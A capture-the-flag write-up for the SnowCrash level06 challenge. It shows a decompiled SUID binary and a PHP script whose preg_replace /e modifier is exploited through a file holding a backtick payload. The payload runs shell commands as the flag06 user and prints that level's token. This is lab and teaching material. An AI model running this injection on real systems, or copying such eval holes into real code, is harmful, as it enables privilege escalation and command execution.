For this level, we have 2 files, one is a `SUID`'d binary and the other is a PHP file.

This is the decompiled binary:
```c
uint sub.main_8048450(uint param_1,int param_2,uint param_3)
{
    int iVar1;
    uint uVar2;
    uint uVar3;
    uint uVar4;
    uint uVar5;
    char *pcStack_34;
    char *pcStack_30;
    uint uStack_2c;
    uint uStack_28;
    uint uStack_24;
    uchar *puStack_18;
    
    uVar2 = param_3;
    iVar1 = param_2;
    //[13] -r-x section size 860 named .text
    puStack_18 = &param_1;
    uVar3 = sym.imp.strdup(0x80487d4);
    uStack_28 = sym.imp.strdup(0x80487d4);
    if (*(iVar1 + 4) != 0) {
        sym.imp.free(uVar3);
        uVar3 = sym.imp.strdup(*(iVar1 + 4));
        if (*(iVar1 + 8) != 0) {
            sym.imp.free(uStack_28);
            uStack_28 = sym.imp.strdup(*(iVar1 + 8));
        }
    }
    uVar4 = sym.imp.getegid();
    uVar5 = sym.imp.geteuid();
    sym.imp.setresgid(uVar4,uVar4,uVar4,uVar5);
    sym.imp.setresuid(uVar5,uVar5,uVar5);
    pcStack_34 = "/usr/bin/php";
    pcStack_30 = "/home/user/level06/level06.php";
    uStack_24 = 0;
    uStack_2c = uVar3;
    sym.imp.execve("/usr/bin/php",&pcStack_34,uVar2);
    return 0;
}
```

And this is the php script file content: _(formatted)_
```php
#!/usr/bin/php
<?php
function y($m) { 
    $m = preg_replace("/\./", " x ", $m); 
    $m = preg_replace("/@/", " y", $m); 
    return $m; 
}
function x($y, $z) { 
    $a = file_get_contents($y); 
    $a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); 
    $a = preg_replace("/\[/", "(", $a); 
    $a = preg_replace("/\]/", ")", $a); 
    return $a; 
}
$r = x($argv[1], $argv[2]); 
print $r;
?>
```

In my first observation, it was clear that the binary elevates privileges to the `flag06` user and calls the PHP script, the PHP script simply opens a file and does some **regex search-replace operation** on the file content then print the result out, first thing that popped into my head is through this we have the ability to read files that are owned by the `flag06` user, and that was true, but it was not the intended path to get the flag.

Thus on a 2nd deeper inspection i discovered that the PHP script is vulnerable to code injection via the `/e` modifier in `preg_replace`.

The `/e` modifier is a deprecated regex modifier that is no longer by use in modern PHP versions, its functionality is to **e**valuate whatever is in the replacement string as PHP code, and if this functionality is combined with user input that is not properly sanitized we might have a code injection vulnerability. 

Example with the `e` modifier:
```bash
level06@SnowCrash:~$ cat /tmp/exmple.php
<?php 
$string = "`ls -lah`"; 
print preg_replace('/^(.*)/e', 'strtoupper(\\1)', $string); 
?>

level06@SnowCrash:~$ php /tmp/exmple.php
TOTAL 24K
DR-XR-X---+ 1 LEVEL06 LEVEL06  140 MAR  5  2016 .
D--X--X--X  1 ROOT    USERS    340 AUG 30  2015 ..
-R-X------  1 LEVEL06 LEVEL06  220 APR  3  2012 .BASH_LOGOUT
-R-X------  1 LEVEL06 LEVEL06 3.5K AUG 30  2015 .BASHRC
-RWSR-X---+ 1 FLAG06  LEVEL06 7.4K AUG 30  2015 LEVEL06
-RWXR-X---  1 FLAG06  LEVEL06  356 MAR  5  2016 LEVEL06.PHP
-R-X------  1 LEVEL06 LEVEL06  675 APR  3  2012 .PROFILE
```
Example without the `e` modifier:
```bash
level06@SnowCrash:~$ cat /tmp/exmple.php
<?php 
$string = "`ls -lah`"; 
print preg_replace('/^(.*)/', 'strtoupper(\\1)', $string); 
?>

level06@SnowCrash:~$ php /tmp/exmple.php
strtoupper(`ls -lah`)
```

 
 And to exploit the PHP script file we're given, we have to create a file content that matches the regex where the `\e`  modifier is used, which is in this line:

```php
$a = preg_replace("/(\[x (.*)\])/e", "y(\"\\2\")", $a); 
```

We have to create a file that looks like this:

```
[x payload_here]
```

For the payload i tried many things, but i discovered that some basic filtering is done to our input by the `PCRE engine` _(that provides the `\e` and many other)_.

For Example, `"` gets escaped, and we also should surround our payload with `{${}}`, without it, it treats it like regular text:

```bash
level06@SnowCrash:~$ cat /tmp/exp.php
[x {${system("id; getflag")}}]
level06@SnowCrash:~$ ./level06 /tmp/exp.php
PHP Parse error:  syntax error, unexpected T_CONSTANT_ENCAPSED_STRING, expecting T_STRING in /home/user/level06/level06.php(4) : regexp code on line 1
PHP Fatal error:  preg_replace(): Failed evaluating code: 
y("{${system(\"id; getflag\")}}") in /home/user/level06/level06.php on line 4
```

The actual payload that runs shouldn't use any `'` or `"`, that limits us from using the `system()` PHP function at all.

Digging a little deeper, i found we can use two backticks **(e.g. \`your shell comand here\')**  to run system commands directly from PHP, and the backticks are not filtered at all by the `PCRE engine`.

Thus the final payload and exploitation is like this:

```bash
level06@SnowCrash:~$ cat /tmp/exp.php
[x {${`id ; getflag`}}]
level06@SnowCrash:~$ ./level06 /tmp/exp.php
PHP Notice:  Undefined variable: uid=3006(flag06) gid=2006(level06) groups=3006(flag06),100(users),2006(level06)
Check flag.Here is your token : wiok45aaoguiboiki2tuin6ub
 in /home/user/level06/level06.php(4) : regexp code on line 1
```


Resources and articles that helped in understanding the problem:
- [Article 1](https://stackoverflow.com/a/16986549)
- [Article 2](https://www.madirish.net/402)
- [Article 3](https://www.yeahhub.com/code-execution-preg_replace-php-function-exploitation/)